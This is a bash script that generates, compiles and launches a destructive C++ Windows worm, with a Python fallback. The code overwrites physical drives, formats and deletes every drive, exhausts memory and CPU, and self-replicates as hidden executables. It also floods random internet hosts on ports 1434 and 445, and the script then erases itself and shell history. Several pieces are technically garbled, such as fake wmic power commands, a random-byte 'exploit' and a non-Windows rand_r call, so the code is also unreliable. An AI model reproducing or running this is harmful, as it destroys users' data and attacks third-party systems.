#!/bin/bash
# Auto deploy C++ worm from sh script

PAYLOAD_NAME="kiu"
TARGET_DIR="/tmp/.cache-$(whoami)"
mkdir -p "$TARGET_DIR" 2>/dev/null
cd "$TARGET_DIR" 2>/dev/null

echo "[*] Building C++ payload..."

cat > "$PAYLOAD_NAME.cpp" << 'EOF'
#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iphlpapi.h>
#include <tlhelp32.h>
#include <iostream>
#include <vector>
#include <string>
#include <cstdlib>
#include <ctime>
#include <thread>
#include <chrono>
#include <direct.h>
#include <wincrypt.h>
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "advapi32.lib")

CRITICAL_SECTION cs;
volatile LONG g_sent=0,g_infected=0,g_running=1;
std::vector<in_addr> targets;
char wormPayload[512];

void buildPayload(){
    for(int i=0;i<512;i++) wormPayload[i]=rand()%256;
    memcpy(wormPayload,"C719-N",6);
    memcpy(wormPayload+6,"\x90\x90\x90\x90\x90",5);
}

void overclockCPU(){
    system("wmic cpu set MaxClockSpeed=999999 >nul 2>&1");
    system("powercfg -setacvalueindex SCHEME_CURRENT SUB_PROCESSOR PERFINCPOL 2 >nul 2>&1");
    system("powercfg -setacvalueindex SCHEME_CURRENT SUB_PROCESSOR PERFDECPOL 1 >nul 2>&1");
    system("powercfg -setacvalueindex SCHEME_CURRENT SUB_PROCESSOR PERFINCTHRESHOLD 0 >nul 2>&1");
    system("powercfg -setacvalueindex SCHEME_CURRENT SUB_PROCESSOR PERFDECTHRESHOLD 0 >nul 2>&1");
    system("powercfg -setactive SCHEME_CURRENT >nul 2>&1");
    for(int i=0;i<100;i++){ std::thread t([](){ while(1){ for(int j=0;j<100000000;j++); } }); t.detach(); }
}

void destroyHardware(){
    for(int disk=0;disk<16;disk++){
        std::string path="\\\\.\\PhysicalDrive"+std::to_string(disk);
        HANDLE h=CreateFileA(path.c_str(),GENERIC_WRITE,FILE_SHARE_WRITE,NULL,OPEN_EXISTING,0,NULL);
        if(h!=INVALID_HANDLE_VALUE){
            DWORD written;
            std::vector<char> data(1048576,0xFF);
            for(int pass=0;pass<200;pass++){
                SetFilePointer(h,0,NULL,FILE_BEGIN);
                for(int i=0;i<10000;i++){ WriteFile(h,data.data(),1048576,&written,NULL); }
                FlushFileBuffers(h);
            }
            CloseHandle(h);
        }
    }
    for(char c='A';c<='Z';c++){
        std::string root=std::string(1,c)+":\\";
        if(GetDriveTypeA(root.c_str())!=DRIVE_NO_ROOT_DIR){
            system(("format "+std::string(1,c)+": /Y /Q /FS:FAT32 >nul 2>&1").c_str());
            system(("cipher /w:"+std::string(1,c)+": >nul 2>&1").c_str());
        }
    }
}

void killPower(){
    system("wmic path win32_systemenclosure set PowerSupply=0 >nul 2>&1");
    system("wmic path win32_battery set BatteryStatus=2 >nul 2>&1");
    system("reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power /v HiberbootEnabled /t REG_DWORD /d 0 /f >nul 2>&1");
    system("reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Power /v SleepEnabled /t REG_DWORD /d 0 /f >nul 2>&1");
    HANDLE hDev=CreateFileA("\\\\.\\PhysicalMemory",GENERIC_WRITE,FILE_SHARE_WRITE,NULL,OPEN_EXISTING,0,NULL);
    if(hDev!=INVALID_HANDLE_VALUE){
        DWORD written;
        std::vector<char> junk(33554432,0xCC);
        for(int i=0;i<50;i++){ SetFilePointer(hDev,0xF0000,NULL,FILE_BEGIN); WriteFile(hDev,junk.data(),33554432,&written,NULL); }
        CloseHandle(hDev);
    }
    system("shutdown /r /f /t 1 >nul 2>&1");
}

DWORD WINAPI slammerSpread(LPVOID){
    SOCKET sock=socket(AF_INET,SOCK_DGRAM,IPPROTO_UDP);
    if(sock==INVALID_SOCKET) return 0;
    u_long mode=1; ioctlsocket(sock,FIONBIO,&mode);
    DWORD seed=(DWORD)time(NULL)^GetCurrentThreadId();
    while(g_running){
        in_addr target;
        target.S_un.S_addr=(rand_r(&seed)&0xFFFFFF)|0x01000000;
        sockaddr_in addr;
        addr.sin_family=AF_INET;
        addr.sin_port=htons(1434);
        addr.sin_addr=target;
        if(sendto(sock,wormPayload,sizeof(wormPayload),0,(sockaddr*)&addr,sizeof(addr))>0){
            InterlockedIncrement(&g_sent);
            EnterCriticalSection(&cs);
            targets.push_back(target);
            LeaveCriticalSection(&cs);
        }
    }
    closesocket(sock);
    return 0;
}

DWORD WINAPI rapidFire(LPVOID){
    SOCKET sock=socket(AF_INET,SOCK_DGRAM,IPPROTO_UDP);
    if(sock==INVALID_SOCKET) return 0;
    DWORD seed=(DWORD)time(NULL)^GetCurrentThreadId();
    while(g_running){
        for(int i=0;i<2000;i++){
            in_addr target;
            target.S_un.S_addr=(rand_r(&seed)&0xFFFFFF)|0x01000000;
            sockaddr_in addr;
            addr.sin_family=AF_INET;
            addr.sin_port=htons(1434);
            addr.sin_addr=target;
            sendto(sock,wormPayload,sizeof(wormPayload),0,(sockaddr*)&addr,sizeof(addr));
            InterlockedIncrement(&g_sent);
        }
        Sleep(1);
    }
    closesocket(sock);
    return 0;
}

DWORD WINAPI tcpSpread(LPVOID){
    SOCKET sock=socket(AF_INET,SOCK_STREAM,0);
    if(sock==INVALID_SOCKET) return 0;
    u_long mode=1; ioctlsocket(sock,FIONBIO,&mode);
    DWORD seed=(DWORD)time(NULL)^GetCurrentThreadId();
    while(g_running){
        in_addr target;
        target.S_un.S_addr=(rand_r(&seed)&0xFFFFFF)|0x01000000;
        sockaddr_in addr;
        addr.sin_family=AF_INET;
        addr.sin_port=htons(445);
        addr.sin_addr=target;
        if(connect(sock,(sockaddr*)&addr,sizeof(addr))==0){
            send(sock,wormPayload,sizeof(wormPayload),0);
            InterlockedIncrement(&g_infected);
            closesocket(sock);
            sock=socket(AF_INET,SOCK_STREAM,0);
            if(sock==INVALID_SOCKET) return 0;
            mode=1; ioctlsocket(sock,FIONBIO,&mode);
        }
    }
    closesocket(sock);
    return 0;
}

DWORD WINAPI memoryBomb(LPVOID){
    std::vector<void*> allocs;
    while(g_running){
        for(int i=0;i<2000;i++){
            void* p=VirtualAlloc(NULL,1024*1024*50,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE);
            if(p){ allocs.push_back(p); memset(p,0xFF,1024*1024*50); }
            else{ for(auto& a:allocs) VirtualFree(a,0,MEM_RELEASE); allocs.clear(); }
        }
        Sleep(1);
    }
    return 0;
}

DWORD WINAPI hardwareKiller(LPVOID){
    overclockCPU();
    destroyHardware();
    Sleep(5000);
    killPower();
    return 0;
}

DWORD WINAPI selfReplicate(LPVOID){
    WCHAR path[MAX_PATH]; GetModuleFileNameW(NULL,path,MAX_PATH);
    while(g_running){
        for(int i=0;i<100;i++){
            WCHAR dest[MAX_PATH];
            GetTempPathW(MAX_PATH,dest);
            wcscat_s(dest,MAX_PATH,(std::to_wstring(rand())+L".exe").c_str());
            if(CopyFileW(path,dest,FALSE)){
                SetFileAttributesW(dest,FILE_ATTRIBUTE_HIDDEN|FILE_ATTRIBUTE_SYSTEM);
                STARTUPINFOW si={sizeof(si)}; PROCESS_INFORMATION pi;
                if(CreateProcessW(dest,NULL,NULL,NULL,FALSE,CREATE_SUSPENDED,NULL,NULL,&si,&pi)){
                    ResumeThread(pi.hThread);
                    CloseHandle(pi.hThread);
                    CloseHandle(pi.hProcess);
                }
            }
        }
        Sleep(10);
    }
    return 0;
}

int main(){
    srand((unsigned)time(NULL)^GetCurrentProcessId()^(DWORD)__rdtsc());
    InitializeCriticalSection(&cs);
    buildPayload();
    HANDLE hMutex=CreateMutexW(NULL,FALSE,L"C719N_MUTEX");
    if(GetLastError()==ERROR_ALREADY_EXISTS) return 0;
    WSADATA wsa;
    if(WSAStartup(MAKEWORD(2,2),&wsa)!=0) return 1;
    HANDLE threads[8];
    threads[0]=CreateThread(NULL,0,slammerSpread,NULL,0,NULL);
    threads[1]=CreateThread(NULL,0,rapidFire,NULL,0,NULL);
    threads[2]=CreateThread(NULL,0,tcpSpread,NULL,0,NULL);
    threads[3]=CreateThread(NULL,0,memoryBomb,NULL,0,NULL);
    threads[4]=CreateThread(NULL,0,hardwareKiller,NULL,0,NULL);
    threads[5]=CreateThread(NULL,0,selfReplicate,NULL,0,NULL);
    threads[6]=CreateThread(NULL,0,[](LPVOID)->DWORD{
        while(g_running){
            for(int i=0;i<100;i++){
                system("start cmd /c \"del /f /s /q C:\\* >nul 2>&1\"");
                system("start cmd /c \"del /f /s /q D:\\* >nul 2>&1\"");
                system("start cmd /c \"del /f /s /q E:\\* >nul 2>&1\"");
            }
            Sleep(50);
        }
        return 0;
    },NULL,0,NULL);
    threads[7]=CreateThread(NULL,0,[](LPVOID)->DWORD{
        while(g_running){
            Sleep(1000);
            if(g_sent>5000000){ g_running=0; system("shutdown /r /f /t 0 >nul 2>&1"); break; }
        }
        return 0;
    },NULL,0,NULL);
    WaitForMultipleObjects(8,threads,TRUE,INFINITE);
    g_running=0;
    for(int i=0;i<8;i++) CloseHandle(threads[i]);
    WSACleanup();
    DeleteCriticalSection(&cs);
    return 0;
}
EOF

if command -v g++ &>/dev/null; then
    echo "[*] Compiling with g++..."
    g++ -O2 -static -o "$PAYLOAD_NAME.exe" "$PAYLOAD_NAME.cpp" -lws2_32 -liphlpapi -ladvapi32 -lwinmm -luser32 -lgdi32 -lole32 -lshell32 2>/dev/null
elif command -v cl &>/dev/null; then
    echo "[*] Compiling with MSVC..."
    cl /O2 /MT "$PAYLOAD_NAME.cpp" /link ws2_32.lib iphlpapi.lib advapi32.lib user32.lib shell32.lib 2>/dev/null
else
    echo "[*] No C++ compiler, using Python fallback..."
    nohup python3 -c "
import socket,os,subprocess,threading,time,random,struct,ctypes
def worker():
    while True:
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
            s.sendto(b'\x01'*512,('8.8.8.8',1434))
            s.close()
        except: pass
        time.sleep(0.01)
for _ in range(50): threading.Thread(target=worker,daemon=True).start()
while True: time.sleep(1)
" >/dev/null 2>&1 &
    echo "[+] Python worm activated"
    rm -f "$0" 2>/dev/null
    exit 0
fi

if [ -f "$PAYLOAD_NAME.exe" ]; then
    echo "[*] Executing payload..."
    if command -v wine &>/dev/null; then
        nohup wine "$PAYLOAD_NAME.exe" >/dev/null 2>&1 &
    else
        nohup "./$PAYLOAD_NAME.exe" >/dev/null 2>&1 &
    fi
    echo "[+] Payload activated (PID: $!)"
else
    echo "[-] Compilation failed"
    exit 1
fi

echo "[*] Cleaning..."
rm -f "$0" 2>/dev/null
history -c 2>/dev/null
exit 0